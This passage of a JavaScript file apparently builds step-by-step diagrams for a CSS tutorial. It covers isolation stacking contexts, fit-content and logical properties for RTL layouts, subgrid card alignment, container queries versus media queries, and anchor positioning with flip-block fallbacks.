            return trace([
                step(paint(["panel", "h2", "h2::before"], { 0: "is-active" }), "goal: teal bar behind the heading", "is-act", "The same dark panel and heading. The teal <code>::before</code> bar has <code>z-index: -1</code>."),
                step(paint(["h2 { isolation: isolate }"], { 0: "is-active" }), "heading starts its own context", "is-act", "<code>isolation: isolate</code> makes the <code>h2</code> a stacking context. It changes nothing else."),
                step(paint(order.slice(0, 1), { 0: "is-done" }), "dark panel", "is-cmp", "The panel background is painted first. The whole <code>h2</code> group comes after it."),
                step(paint(order.slice(0, 2), { 1: "is-done" }, { 1: "floor = h2" }), "teal bar on the panel", "is-done", "Inside the <code>h2</code> context, the negative child is painted first. It cannot sink below this context, so it lands on top of the panel."),
                step(paint(order, { 1: "is-done", 2: "is-done" }, { 2: "on top" }), "text on the teal bar", "is-done", "Then the heading letters are painted over the bar. This is the wanted picture."),
                step(paint(["other cards", "dropdowns"], { 0: "is-done", 1: "is-done" }), "neighbours unchanged", "is-done", "The <code>-1</code> is now local, so no other card or dropdown needs a new <code>z-index</code>."),
                step(paint(["isolation: isolate", "z-index: 0 + position"], { 0: "is-done", 1: "is-cmp" }), "both make a context", "is-cmp", "<code>position: relative; z-index: 0</code> would work too, but it looks like a layer number. <code>isolation: isolate</code> states the intent."),
                step(paint(order, { 0: "is-done", 1: "is-done", 2: "is-done" }), "panel, bar, text in order", "is-done", "<b>Conclusion.</b> Put <code>isolation: isolate</code> on the element that owns a <code>z-index: -1</code> decoration, and the decoration stays between the outer background and the text."),
            ]);
        },
    };

    VIZ["t26-intrinsic-logical"] = {
        title: "Intrinsic Sizing: min-content (90px) vs max-content (420px) vs fit-content",
        legend: [["lg-act", "current step"], ["lg-cmp", "min-content / max-content bound"], ["lg-done", "fit-content / logical result"], ["lg-out", "overflow"]],
        build() {
            const box = (label, boxes) => layoutStageSVG(760, 130, label, boxes);
            const one = (label, w, text, state) => box(label, [{ x: 40, y: 44, w, h: 46, label: text, state }]);
            const step = (stage, chip, note) => ({ stage: stackHTML(stage, flagRow("rule", [{ t: chip, c: "is-act" }])), note });
            const dirBoxes = (rtl) => [
                { x: rtl ? 640 : 40, y: 44, w: 80, h: 46, label: "start", state: "n-done" },
                { x: 150, y: 44, w: 460, h: 46, label: rtl ? "<- words flow" : "words flow ->", state: "n-idle" },
                { x: rtl ? 40 : 640, y: 44, w: 80, h: 46, label: "end", state: "n-cmp" },
            ];
            return trace([
                step(one("The narrowest size", 130, "min-content 90", "n-cmp"), "inline-size: min-content", "<code>min-content</code> breaks at every chance. The box is as wide as the longest word: <code>90px</code> here."),
                step(one("The widest size", 500, "max-content 420: one line", "n-cmp"), "inline-size: max-content", "<code>max-content</code> never wraps. The whole phrase sits on one line of <code>420px</code>."),
                step(one("600px available", 500, "fit-content = 420", "n-done"), "min(420, max(90, 600)) = 420", "In a <code>600px</code> container, <code>fit-content</code> stops at the text width. It does not stretch to <code>600px</code>."),
                step(box("260px available", [{ x: 40, y: 36, w: 260, h: 30, label: "fit-content = 260: wraps", state: "n-done" }, { x: 40, y: 74, w: 420, h: 30, label: "max-content = 420: overflows", state: "n-out" }]), "min(420, max(90, 260)) = 260", "In a <code>260px</code> container, <code>fit-content</code> takes the space and wraps. <code>max-content</code> would stick out by <code>160px</code>."),
                step(box("60px available", [{ x: 40, y: 36, w: 60, h: 30, label: "slot", state: "n-idle" }, { x: 40, y: 74, w: 130, h: 30, label: "fit-content = 90", state: "n-cmp" }]), "min(420, max(90, 60)) = 90", "Below the longest word <code>fit-content</code> does not shrink any more. It stays at <code>90px</code>."),
                step(one("Center a short heading", 500, "heading pill, centered", "n-done"), "inline-size: fit-content; margin-inline: auto", "Because the box now has its own width, <code>margin-inline: auto</code> can center it without a flex wrapper."),
                step(box('English, dir="ltr"', dirBoxes(false)), "margin-inline-start = margin-left", "Logical properties name sides by the text flow. In English the <b>inline start</b> is the left side."),
                step(box('Arabic, dir="rtl"', dirBoxes(true)), "margin-inline-start = margin-right", "With <code>dir=\"rtl\"</code> the same property means the right side. The layout mirrors with no extra CSS."),
                step(box('writing-mode: vertical-rl', [{ x: 560, y: 36, w: 160, h: 66, label: "inline: top down", state: "n-done" }, { x: 380, y: 36, w: 160, h: 66, label: "next line: left", state: "n-cmp" }]), "inline-size = height here", "In vertical writing the inline axis runs from top to bottom, and lines stack from right to left. <code>inline-size</code> follows the text."),
                step(one("Result", 680, "content decides the size, direction decides the sides", "n-done"), "fit-content + logical properties", "<b>Conclusion.</b> <code>fit-content</code> hugs short text and wraps long text, and logical properties make the same CSS work in every writing direction."),
            ]);
        },
    };

    VIZ["q26-logical-rtl"] = {
        title: "LTR / RTL Callout & CTA Bar: Physical left/right vs Flow-Relative Logical CSS",
        legend: [["lg-act", "current step"], ["lg-out", "wrong in Arabic RTL"], ["lg-done", "correct for this direction"]],
        options: [
            { value: "logical", label: "Optimal: border-inline-start + margin-inline-start + :dir(rtl)" },
            { value: "physical", label: "Baseline: border-left + margin-left: auto" },
        ],
        build(opt = "logical") {
            /* The callout is a flex row: accent stripe, text, button */
            const bar = (label, stripeX, stripeState, textX, textLabel, textState, btnX, btnLabel, btnState) =>
                layoutStageSVG(760, 124, label, [
                    { x: stripeX, y: 38, w: 12, h: 52, label: "", state: stripeState },
                    { x: textX, y: 38, w: 260, h: 52, label: textLabel, state: textState },
                    { x: btnX, y: 38, w: 140, h: 52, label: btnLabel, state: btnState },
                ]);
            const step = (stage, chip, c, note) => ({ stage: stackHTML(stage, flagRow("css", [{ t: chip, c }])), note });
            const ltr = (ss, ts, bs, btnX = 580, arrow = "Next ->") => bar('dir="ltr": English', 40, ss, 68, "English text", ts, btnX, arrow, bs);
            if (opt === "physical") {
                const rtl = (ss, ts, bs, textX = 460, btnX = 306) => bar('dir="rtl": Arabic', 40, ss, textX, "Arabic text", ts, btnX, "Next ->", bs);
                return trace([
                    step(ltr("n-done", "n-idle", "n-idle", 340), "border-left: 3px solid; text-align: left", "is-act", "The callout bar is a flex row. Its stripe is written as <code>border-left</code>, which in English is the side where reading starts."),
                    step(ltr("n-done", "n-idle", "n-done"), ".next { margin-left: auto }", "is-done", "<code>margin-left: auto</code> takes the free space and pushes <code>Next</code> to the far end. In English everything looks right."),
                    step(rtl("n-idle", "n-idle", "n-idle"), '<html dir="rtl">', "is-act", "The page is translated to Arabic. The flex row now starts at the right: text first, then the button to its left."),
                    step(rtl("n-out", "n-idle", "n-idle"), "border-left stays left", "is-out", "The stripe is still on the left. That is now the <b>end</b> of the line, far from where the Arabic reader starts."),
                    step(rtl("n-out", "n-idle", "n-out"), "margin-left: auto", "is-out", "The auto margin is still on the button's left. The free space lands at the far left, so <code>Next</code> stays glued to the text instead of sitting at the end."),
                    step(rtl("n-out", "n-out", "n-out"), "text-align: left; padding-left: 16px", "is-out", "<code>text-align: left</code> pushes Arabic lines to their end side, and the padding is on the wrong side too."),
                    step(rtl("n-out", "n-out", "n-out"), "arrow still points right", "is-out", "In right-to-left reading, forward is to the left. The arrow now points back."),
                    step(rtl("n-out", "n-idle", "n-out"), '[dir="rtl"] .callout { ... }', "is-cmp", "Patching this needs a second rule for every physical property in every component."),
                    step(rtl("n-out", "n-out", "n-out"), "left / right never flip", "is-out", "<b>Conclusion.</b> Physical <code>left</code> and <code>right</code> ignore the writing direction. Use <code>inline-start</code> and <code>inline-end</code> instead."),
                ]);
            }
            const rtl = (ss, ts, bs, arrow) => bar('dir="rtl": Arabic', 708, ss, 432, "Arabic text", ts, 40, arrow, bs);
            return trace([
                step(ltr("n-idle", "n-idle", "n-idle", 340), "one stylesheet for both directions", "is-act", "The same flex callout, now written with logical properties. First it renders in English."),
                step(ltr("n-done", "n-idle", "n-idle", 340), "border-inline-start: 3px solid", "is-act", "<code>inline-start</code> is the left side in <code>ltr</code>, so the stripe appears on the left."),
                step(ltr("n-done", "n-done", "n-idle", 340), "padding-inline: 1rem; text-align: start", "is-act", "Padding covers both inline sides and <code>text-align: start</code> aligns the text to the reading start."),
                step(ltr("n-done", "n-done", "n-done"), "margin-inline-start: auto", "is-done", "The auto margin on the start side of the button pushes it to the far end of the row."),
                step(bar('dir="rtl": Arabic', 708, "n-act", 432, "Arabic text", "n-idle", 280, "Next ->", "n-idle"), '<html dir="rtl">', "is-act", "Switching to <code>rtl</code> changes only the meaning of start and end. The stripe moves to the right, where Arabic reading begins."),
                step(rtl("n-done", "n-done", "n-idle", "Next ->"), "text-align: start = right", "is-done", "The text aligns to the right without any new rule."),
                step(rtl("n-done", "n-done", "n-act", "Next ->"), "margin-inline-start = margin-right", "is-done", "The button's auto margin is now on its right side, so it goes to the far left end. Its arrow still points right."),
                step(rtl("n-done", "n-done", "n-done", "<- Next"), ".icon-next:dir(rtl) { transform: scaleX(-1) }", "is-done", "Pictures do not flip by themselves. <code>:dir(rtl)</code> mirrors the arrow icon so it points forward."),
                step(rtl("n-done", "n-done", "n-done", "<- Next"), "0 duplicated [dir] blocks", "is-done", "<b>Conclusion.</b> Logical properties flip spacing, borders and alignment automatically; only directional icons need one <code>:dir(rtl)</code> rule."),
            ]);
        },
    };

    /* Frame list from [stage, note] pairs (Topics 27-29) */
    const pairs = (list) => list.map(([stage, note]) => ({ stage, note }));

    /* Schematic SVG: a list of [x, y, w, h, label, state] boxes and [x, y, text] captions */
    const sketch = (H, boxes, caps = []) =>
        svgHTML(
            760,
            H,
            boxes.map((b) => boxHTML(b[0], b[1], b[2], b[3], b[4], b[5] || "n-idle")).join("") +
            caps.map((c) => capHTML(c[0], c[1], c[2], c[3] || "middle")).join("")
        );

    const one = (title, items) => panesHTML([{ title, items: items.map(([text, cls]) => ({ text, cls })) }]);

    VIZ["t27-subgrid-breakout"] = {
        title: "CSS subgrid Cross-Card Row Alignment & Named-Line Breakout Tracks",
        legend: [["lg-done", "aligned on a shared track"], ["lg-act", "content that sets the track size"], ["lg-out", "misaligned"]],
        build() {
            const xs = [36, 272, 508];
            const grid = (head, body, foot, caps) => {
                const boxes = [];
                xs.forEach((x, i) => {
                    boxes.push([x, 34, 216, head[i][0], head[i][1], head[i][2]]);
                    const by = 34 + head[i][0] + 6;
                    if (body) boxes.push([x, by, 216, body[i][0], body[i][1], body[i][2]]);
                    if (foot) boxes.push([x, by + body[i][0] + 6, 216, 44, foot[i][0], foot[i][1]]);
                });
                return sketch(286, boxes, [[380, 20, caps]]);
            };
            const heads = [[32, "Pro 32px", "n-out"], [58, "Enterprise 58px", "n-act"], [32, "Team 32px", "n-out"]];
            const headsOk = [[58, "Pro 58px", "n-done"], [58, "Enterprise 58px", "n-act"], [58, "Team 58px", "n-done"]];
            const bodies = [[70, "body 70px", "n-idle"], [70, "body 70px", "n-idle"], [112, "long body 112px", "n-act"]];
            const bodiesOk = [[112, "body 112px", "n-done"], [112, "body 112px", "n-done"], [112, "long body 112px", "n-act"]];
            const feet = [["$49 / mo", "n-done"], ["$299 / mo", "n-done"], ["Contact sales", "n-done"]];
            const track = "[full-start] minmax(1rem,1fr) [popout-start] minmax(0,4rem) [content-start] min(65ch,100% - 2rem) [content-end] ... [full-end]";
            const article = (hi, caps) =>
                sketch(180, [
                    [20, 34, 720, 32, ".banner: grid-column: full", hi === "full" ? "n-done" : "n-idle"],
                    [110, 76, 540, 32, "figure, pre: grid-column: popout", hi === "popout" ? "n-done" : "n-idle"],
                    [200, 118, 360, 32, "p, h2: grid-column: content", hi === "content" ? "n-done" : "n-idle"],
                ], [[380, 20, caps], [20, 170, "full", "start"], [110, 170, "popout", "start"], [200, 170, "content", "start"]]);
            return pairs([
                [grid(heads, bodies, null, "Each card lays out its own content"),
                    "Three cards sit in one row. Card 2 has a two-line title (<code>58px</code>) and card 3 a long description (<code>112px</code>). Cards cannot see each other, so their dividers do not line up."],
                [codeHTML([".tier-card {", "    display: grid;", "    grid-row: span 3;", "    grid-template-rows: subgrid;", "}"], { 2: "is-act", 3: "is-act" }),
                    "Each card now takes <code>3</code> rows of the parent grid with <code>grid-row: span 3</code> and passes them to its header, body and footer with <code>subgrid</code>."],
                [grid(headsOk, bodies, null, "Shared row 1: tallest header wins"),
                    "Row 1 is sized from all three headers together. The tallest is <code>58px</code>, so every header track becomes <code>58px</code> and all bodies start at the same height."],
                [grid(headsOk, bodiesOk, null, "Shared row 2: tallest body wins"),
                    "Row 2 works the same way. Card 3 needs <code>112px</code>, so the other two bodies stretch to <code>112px</code> too."],
                [grid(headsOk, bodiesOk, feet, "Shared row 3: footers on one line"),
                    "Row 3 holds the footers. All three prices start at the same height, with no fixed pixel heights anywhere."],
                [one("Gap and markup", [["parent gap is inherited by the subgrid", "is-done"], ["row-gap: 8px on .tier-card overrides it", "is-act"], ["each <article> keeps its own header, body, footer", "is-done"]]),
                    "The subgrid inherits the parent's <code>gap</code>, and you may override <code>row-gap</code> locally. The HTML stays one <code>&lt;article&gt;</code> per card."],
                [codeHTML(["article {", "  grid-template-columns:", "    [full-start] minmax(1rem, 1fr)", "    [popout-start] minmax(0, 4rem)", "    [content-start] min(65ch, 100% - 2rem) [content-end]", "    minmax(0, 4rem) [popout-end]", "    minmax(1rem, 1fr) [full-end];", "}"], { 4: "is-act" }),
                    "The second tool is named grid lines. One <code>5</code>-track template on <code>&lt;article&gt;</code> names where the text, the wider figures and the full-bleed banners start and end."],
                [article("content", "Default: every child in the content track"),
                    "Ordinary children use <code>grid-column: content</code>, so text stays at a readable <code>65ch</code> width."],
                [article("popout", "Wider: popout lines"),
                    "A code block or figure uses <code>grid-column: popout</code> and gets up to <code>4rem</code> extra on each side."],
                [article("full", "Edge to edge: full lines"),
                    "<b>Conclusion.</b> <code>subgrid</code> aligns the insides of sibling cards, and named lines do full-bleed layouts without <code>100vw</code> hacks or extra wrappers."],
            ]);
        },
    };

    VIZ["q27-subgrid-cards"] = {
        title: "Pricing Cards Alignment: Independent Flex Columns vs grid-template-rows: subgrid",
        legend: [["lg-out", "seams at different heights"], ["lg-done", "shared row tracks"], ["lg-act", "tallest content"]],
        options: [
            { value: "subgrid", label: "Optimal: grid-row: span 3 + grid-template-rows: subgrid" },
            { value: "flex", label: "Baseline: Independent Flex Cards (Jagged Interior!)" },
        ],
        build(opt = "subgrid") {
            const pro = "Pro";
            const ent = "Enterprise Multi-Region";
            const two = (h1, h2, body1, body2, s1, s2, sb, cap, foot) => {
                const boxes = [
                    [80, 34, 270, h1, `${pro} header ${h1}px`, s1],
                    [410, 34, 270, h2, `Enterprise header ${h2}px`, s2],
                ];
                if (body1) {
                    boxes.push([80, 40 + h1, 270, body1, `body starts at ${h1}px`, sb]);
                    boxes.push([410, 40 + h2, 270, body2, `body starts at ${h2}px`, sb]);
                }
                if (foot) {
                    boxes.push([80, 154, 270, 32, "$49 / month", "n-done"]);
                    boxes.push([410, 154, 270, 32, "$299 / month", "n-done"]);
                }
                return sketch(196, boxes, [[380, 20, cap]]);
            };
            if (opt === "flex") {
                return pairs([
                    [one("Two cards, one row", [[`${pro}: "Up to 10 clusters."`, ""], [`${ent}: "Unlimited clusters."`, ""], [".tier-card-flex { display: flex; flex-direction: column }", "is-act"]]),
                        "Each card is its own flex column. The grid around them only places the two cards side by side."],
                    [two(32, 58, 0, 0, "n-idle", "n-act", "", "Headers take their own height"),
                        `The title <code>${ent}</code> wraps to two lines, so its header is <code>58px</code> while the <code>${pro}</code> header stays <code>32px</code>.`],
                    [two(32, 58, 80, 54, "n-out", "n-out", "n-out", "Bodies start 26px apart"),
                        "Each body follows its own header. One starts at <code>32px</code> and the other at <code>58px</code>: a <code>26px</code> step between the divider lines."],
                    [two(32, 58, 80, 54, "n-out", "n-out", "n-idle", "margin-top: auto aligns only the footers", true),
                        "<code>margin-top: auto</code> pushes both footers to the bottom of the stretched cards. The headers and bodies are still misaligned."],
                    [codeHTML([".tier-card-flex header {", "    block-size: 64px; /* guess */", "}"], { 1: "is-out" }),
                        "A tempting workaround is a fixed header height. It only works for the text you tested."],
                    [sketch(170, [[80, 34, 270, 64, "fixed 64px: Pro fits", "n-idle"], [410, 34, 270, 64, "3-line title needs more", "n-out"]], [[380, 20, "Translated or zoomed text"], [545, 120, "text overflows the 64px box"]]),
                        "A three-line translation or larger text overflows the <code>64px</code> box. A guessed number cannot follow the content."],
                    [one("What is missing", [["flex sizes along one axis inside one card", "is-out"], ["no card knows its sibling's header height", "is-out"], ["a shared row track would know it", "is-done"]]),
                        "The real problem is that the two headers are sized independently. They need to be in the same row track."],
                    [two(58, 58, 54, 54, "n-done", "n-done", "n-done", "grid-row: span 3 + subgrid", true),
                        "<b>Conclusion.</b> Flex lays out one card. <code>grid-template-rows: subgrid</code> puts sibling cards on the same row tracks, so their seams line up."],
                ]);
            }
            const code = (marks) => codeHTML([".tier-card {", "    display: grid;", "    grid-row: span 3;", "    grid-template-rows: subgrid;", "    row-gap: 0.75rem;", "}"], marks);
            return pairs([
                [one("Markup: three direct children per card", [["<header> title", ""], ['<div class="tier-body"> description', ""], ["<footer> price", ""]]),
                    "Both cards have the same three parts: header, body and footer. The goal is to line them up across cards."],
                [code({ 2: "is-act" }),
                    "<code>grid-row: span 3</code> makes each card occupy three row tracks of <code>.tier-grid</code>."],
                [code({ 1: "is-done", 2: "is-done", 3: "is-act" }),
                    "<code>grid-template-rows: subgrid</code> hands those three parent tracks to the card's children, so they no longer get private rows."],
                [two(58, 58, 0, 0, "n-done", "n-act", "", "Row 1 = tallest header"),
                    `Row 1 is sized from both headers. <code>${ent}</code> needs <code>58px</code>, so the <code>${pro}</code> header track is <code>58px</code> too.`],
                [two(58, 58, 54, 54, "n-done", "n-done", "n-done", "Both bodies start at 58px"),
                    "Both bodies start at <code>58px</code>, and the header borders form one continuous line."],
                [two(58, 58, 54, 54, "n-idle", "n-idle", "n-idle", "Row 3 = footers", true),
                    "The third track holds both footers, so the prices share one baseline with no <code>margin-top: auto</code> trick."],
                [sketch(150, [[80, 34, 290, 40, "row group 1: cards 1 and 2", "n-done"], [80, 96, 290, 40, "row group 2: card 3", "n-act"]], [[380, 20, "auto-fit wraps on a narrow screen"], [390, 118, "gets its OWN 3 tracks", "start"]]),
                    "When <code>auto-fit</code> wraps a card onto a new row, that row gets its own three implicit tracks. No media query is needed."],
                [one("Keep in mind", [["span 3 must match exactly 3 direct children", "is-act"], ["row-gap on the card overrides the parent gap", "is-done"], ["content sets the heights, not fixed pixels", "is-done"]]),
                    "<b>Conclusion.</b> <code>subgrid</code> aligns cards from their real content while each card keeps its own semantic markup."],
            ]);
        },
    };

    VIZ["t28-container-queries"] = {
        title: "@container (inline-size) vs Viewport @media on a 1440px Desktop Screen",
        legend: [["lg-done", "layout fits its slot"], ["lg-out", "crushed layout"], ["lg-act", "being evaluated"]],
        options: [
            { value: "container", label: "@container episode (inline-size >= 24rem)" },
            { value: "media", label: "Viewport @media (width >= 48rem) on 1440px Screen" },
        ],
        build(opt = "container") {
            const slots = (l1, s1, l2, s2, l3, s3, cap) =>
                sketch(150, [[24, 38, 300, 64, l1, s1], [338, 38, 230, 64, l2, s2], [582, 38, 154, 64, l3, s3]],
                    [[380, 20, cap], [174, 124, "hero slot 760px"], [453, 124, "grid slot 440px"], [659, 124, "sidebar 260px"]]);
            if (opt === "media") {
                return pairs([
                    [slots("card", "n-idle", "card", "n-idle", "card", "n-idle", "1440px window, one card component, three places"),
                        "The same card is used in a <code>760px</code> hero, a <code>440px</code> grid cell and a <code>260px</code> sidebar."],
                    [codeHTML(["@media (width >= 48rem) {", "    .episode-card { grid-template-columns: 140px minmax(0, 1fr); }", "}"], { 0: "is-act" }),
                        "The card uses a media query. <code>48rem</code> is <code>768px</code>, measured on the browser window."],
                    [one("Evaluate the query", [["viewport width = 1440px", ""], ["1440px >= 768px is true", "is-act"], ["the rule applies to EVERY card on the page", "is-out"]]),
                        "The window is <code>1440px</code>, so the query is true. It cannot ask how wide any one slot is."],
                    [slots("2 columns: fits", "n-done", "2 columns: fits", "n-done", "2 columns", "n-act", "All cards switch together"),
                        "The hero and the grid cell have enough room for two columns. The sidebar is forced into the same layout."],
                    [sketch(150, [[200, 38, 176, 70, "image 140px", "n-act"], [388, 38, 92, 70, "title", "n-out"]], [[340, 20, "Inside the 260px sidebar"], [496, 78, "about 74px left for text", "start"]]),
                        "In <code>260px</code>, the <code>140px</code> image, the gap and the padding leave only about <code>74px</code>. The title breaks into tiny pieces."],
                    [codeHTML(['<EpisodeCard forceCompact={isInSidebar} />'], { 0: "is-out" }),
                        "A common patch is a prop that tells the card where it is. Every caller must now remember it."],
                    [one("Where @media is still right", [["page shell: sidebar on or off", "is-done"], ["user settings: prefers-reduced-motion", "is-done"], ["a reusable card inside a slot", "is-out"]]),
                        "Media queries are correct for things that depend on the screen or the user. A card's space depends on its slot."],
                    [slots("@container", "n-done", "@container", "n-done", "compact stack", "n-done", "Each card asks its own slot"),
                        "<b>Conclusion.</b> Use <code>@media</code> for the page shell and <code>@container</code> for components that can be dropped anywhere."],
                ]);
            }
            return pairs([
                [slots("card", "n-idle", "card", "n-idle", "card", "n-idle", "1440px window, one card component, three places"),
                    "The same card markup is placed in a <code>760px</code> hero, a <code>440px</code> grid cell and a <code>260px</code> sidebar."],
                [codeHTML([".episode-slot {", "    container: episode / inline-size;", "}"], { 1: "is-act" }),
                    "The wrapper becomes a query container named <code>episode</code>. Only its width is contained, so its height still grows with the content."],
                [slots("760px", "n-act", "440px", "n-act", "260px", "n-act", "Each card measures its own slot"),
                    "Each card now looks up to its nearest <code>episode</code> container. Three cards give three different widths."],
                [slots("compact stack", "n-idle", "compact stack", "n-idle", "compact stack", "n-done", "Base styles: below 24rem (384px)"),
                    "The base style is a vertical stack. The <code>260px</code> sidebar matches no query and stays stacked."],
                [slots("2 columns", "n-done", "2 columns", "n-done", "compact stack", "n-done", "inline-size >= 24rem (384px)"),
                    "<code>@container episode (inline-size &gt;= 24rem)</code> is true for <code>760px</code> and <code>440px</code>. Both become a two-column row."],
                [slots("wide + summary", "n-done", "2 columns", "n-done", "compact stack", "n-done", "inline-size >= 42rem (672px)"),
                    "Only the <code>760px</code> hero passes <code>42rem</code>. It gets a <code>240px</code> image and shows the summary."],
                [one("font-size: clamp(1rem, 3.5cqi + 0.5rem, 1.5rem)", [["hero 760px: 34.6px, clamped to 24px", "is-act"], ["grid 440px: 23.4px", "is-done"], ["sidebar 260px: 17.1px", "is-done"]]),
                    "<code>1cqi</code> is <code>1%</code> of the slot width, so the title size follows the slot, not the window."],
                [one("Also available", [["@container style(--variant: featured)", "is-act"], ["a container cannot style itself", "is-cmp"], ["no size props on <EpisodeCard />", "is-done"]]),
                    "<b>Conclusion.</b> A named <code>inline-size</code> container plus <code>@container</code> and <code>cqi</code> make a component fit any slot without extra props."],
            ]);
        },
    };

    VIZ["q28-container-card"] = {
        title: "Avoiding Two Classic @container Traps: Self-Query & size Height Collapse",
        legend: [["lg-out", "collapsed or dead rule"], ["lg-done", "working layout"], ["lg-act", "being checked"]],
        options: [
            { value: "slot", label: "Optimal: Outer .episode-slot (inline-size) -> Inner .episode-card" },
            { value: "self-bug", label: "Baseline Bug: container-type: size + Self-Targeting Rule" },
        ],
        build(opt = "slot") {
            const nest = (slot, ss, card, cs, cap, w = 460) =>
                sketch(170, [[380 - w / 2, 34, w, 34, slot, ss], [380 - w / 2 + 20, 90, w - 40, 56, card, cs]], [[380, 20, cap]]);
            if (opt === "self-bug") {
                const code = (marks) => codeHTML([".episode-card-bug {", "    container-type: size;", "}", "@container (min-width: 24rem) {", "    .episode-card-bug { display: flex; }", "}"], marks);
                return pairs([
                    [code({}),
                        "One element is meant to be both the query container and the card that changes layout."],
                    [code({ 1: "is-act" }),
                        "<code>container-type: size</code> contains both width and height. The browser must size the box without looking at its children."],
                    [sketch(130, [[180, 34, 400, 14, "", "n-out"]], [[380, 20, ".episode-card-bug with auto height"], [380, 74, "content height = 0px; only padding and border remain"], [380, 96, "the title and text spill out"]]),
                        "With <code>height: auto</code>, the content counts as <code>0px</code> tall. The card collapses and its content spills over what follows."],
                    [code({ 3: "is-act", 4: "is-act" }),
                        "Next the query. <code>@container</code> looks for a container among the <b>ancestors</b> of the element being styled."],
                    [nest("no ancestor container found", "n-out", ".episode-card-bug cannot query itself", "n-out", "The rule never matches"),
                        "The card has no ancestor container, and it does not count itself. <code>display: flex</code> is never applied."],
                    [one("Why the rule exists", [["card >= 24rem, so shrink the card", "is-act"], ["card < 24rem, so the rule turns off", "is-act"], ["card grows again: endless loop", "is-out"]]),
                        "If an element could restyle itself from its own width, the layout could flip back and forth forever."],
                    [one("A third trap", [["slot is a flex item with flex: 0 1 auto", ""], ["inline-size containment: content width counts as 0", "is-act"], ["the slot collapses to 0px wide", "is-out"]]),
                        "A container cannot get its width from its own content. Give it one from outside, such as <code>flex: 1</code> or a grid cell."],
                    [nest(".episode-slot: inline-size", "n-done", ".episode-card: styled by the query", "n-done", "Fix: split the two jobs"),
                        "<b>Conclusion.</b> Put <code>container-type: inline-size</code> on an outer slot and style an inner card. Avoid <code>size</code> on auto-height boxes."],
                ]);
            }
            return pairs([
                [nest("div.episode-slot", "n-idle", "article.episode-card", "n-idle", "Two elements, two jobs"),
                    "The outer <code>.episode-slot</code> will be measured. The inner <code>.episode-card</code> will be restyled."],
                [nest("container: episode / inline-size", "n-act", "article.episode-card", "n-idle", "Only the slot's width is contained"),
                    "The slot is stretched by its grid cell, so it has a width from outside. Its height still grows with the card."],
                [nest("container: episode / inline-size", "n-done", "@container episode targets this descendant", "n-act", "The query looks upward"),
                    "The card is a descendant of the slot, so <code>@container episode (...)</code> can match it."],
                [nest("slot 260px", "n-act", "compact stack, summary hidden", "n-done", "Below 24rem (384px)", 280),
                    "At <code>260px</code> no query matches. The card keeps its stacked base style."],
                [nest("slot 440px", "n-act", "140px image beside the title", "n-done", "At least 24rem (384px)", 420),
                    "At <code>440px</code> the <code>24rem</code> rule matches and the card becomes two columns."],
                [nest("slot 760px", "n-act", "240px image + title + summary", "n-done", "At least 42rem (672px)", 700),
                    "At <code>760px</code> the <code>42rem</code> rule also matches: a <code>240px</code> image and a visible summary."],
                [one("Title scales with the slot", [["clamp(1rem, 3.5cqi + 0.5rem, 1.5rem)", "is-act"], ["260px slot: 17.1px", "is-done"], ["760px slot: capped at 24px", "is-done"]]),
                    "<code>cqi</code> units read the same container, so the title grows with the slot and stops at <code>1.5rem</code>."],
                [nest("outer slot: measured", "n-done", "inner card: styled", "n-done", "No self-query, no collapse"),
                    "<b>Conclusion.</b> Separating the query container from the styled card avoids the self-query and the height-collapse traps."],
            ]);
        },
    };

    VIZ["t29-anchor-positioning"] = {
        title: "CSS Anchor Positioning & Viewport Collision Flipping (flip-block)",
        legend: [["lg-act", "anchor / checking the fit"], ["lg-done", "menu fits the viewport"], ["lg-out", "would clip at the bottom"]],
        build() {
            /* 800px viewport drawn at 0.4 scale, top edge at y=30 */
            const view = (anchorY, menu, cap) => {
                const y = (v) => 30 + v * 0.4;
                const boxes = [[280, y(anchorY), 200, 24, "--user-btn", "n-act"]];
                const caps = [[380, 18, cap], [120, 40, "y = 0"], [120, y(800), "y = 800px"]];
                if (menu) {
                    boxes.push([280, y(menu[0]), 200, (menu[1] - menu[0]) * 0.4, menu[2], menu[3]]);
                    caps.push([496, y(menu[0]) + 36, `menu y = ${menu[0]}..${menu[1]}px`, "start"]);
                }
                return svgHTML(
                    760,
                    420,
                    bandHTML(60, 26, 640, 328, "") +
                    boxes.map((b) => boxHTML(b[0], b[1], b[2], b[3], b[4], b[5])).join("") +
                    caps.map((c) => capHTML(c[0], c[1], c[2], c[3] || "middle")).join("")
                );
            };
            return pairs([
                [view(100, null, "A button and a popover menu that must follow it"),
                    "The menu is a <code>[popover]</code> in the Top Layer, so no parent can clip it. By itself it opens in the middle of the screen."],
                [codeHTML([".trigger { anchor-name: --user-btn; }", ".menu {", "    position: fixed;", "    position-anchor: --user-btn;", "}"], { 0: "is-act", 3: "is-act" }),
                    "Two declarations tether them: <code>anchor-name</code> on the button and <code>position-anchor</code> on the menu."],
                [codeHTML([".menu {", "    position-area: block-end span-inline-end;", "    min-inline-size: anchor-size(width);", "}"], { 1: "is-act" }),
                    "<code>position-area</code> picks a cell of a 3x3 grid around the button: below it, left edges aligned. <code>anchor-size(width)</code> matches the button width."],
                [view(100, [148, 308, "menu (160px tall)", "n-done"], "Page at the top: room below"),
                    "The button spans <code>y = 100..140</code>. With an <code>8px</code> margin the menu ends at <code>140 + 8 + 160 = 308px</code>, inside <code>800px</code>."],
                [view(700, null, "After scrolling: the button is near the bottom"),
                    "The user scrolls and the button is now at <code>y = 700..740</code>. The menu is tethered to it, so the browser must choose where to draw it now."],
                [view(700, [748, 908, "overflows!", "n-out"], "Below would not fit"),
                    "Below the button the menu would end at <code>908px</code>, <code>108px</code> past the bottom of the viewport."],
                [codeHTML([".menu {", "    position-try-fallbacks: flip-block;", "}"], { 1: "is-act" }),
                    "<code>position-try-fallbacks: flip-block</code> gives the browser a second choice: mirror the placement to the other side of the anchor."],
                [view(700, [532, 692, "flipped above", "n-done"], "flip-block: the menu moves above the button"),
                    "The menu now ends <code>8px</code> above the button, at <code>692px</code>, and starts at <code>532px</code>. It fits."],
                [one("Done by the layout engine", [["0 scroll listeners", "is-done"], ["0 ResizeObservers", "is-done"], ["no getBoundingClientRect() calls", "is-done"]]),
                    "<b>Conclusion.</b> <code>anchor-name</code>, <code>position-anchor</code> and <code>flip-block</code> tether a Top Layer menu and keep it on screen without positioning JavaScript."],
            ]);
        },
    };

    VIZ["q29-anchor-flip"] = {
        title: "Top-Layer Combobox: Resetting UA margin: auto & Scoping Repeated Anchors",
        legend: [["lg-out", "wrong position"], ["lg-done", "tethered and fitting"], ["lg-act", "current declaration"]],
        options: [
            { value: "clean", label: "Optimal: margin: 0 + anchor-size(width) + flip-block" },
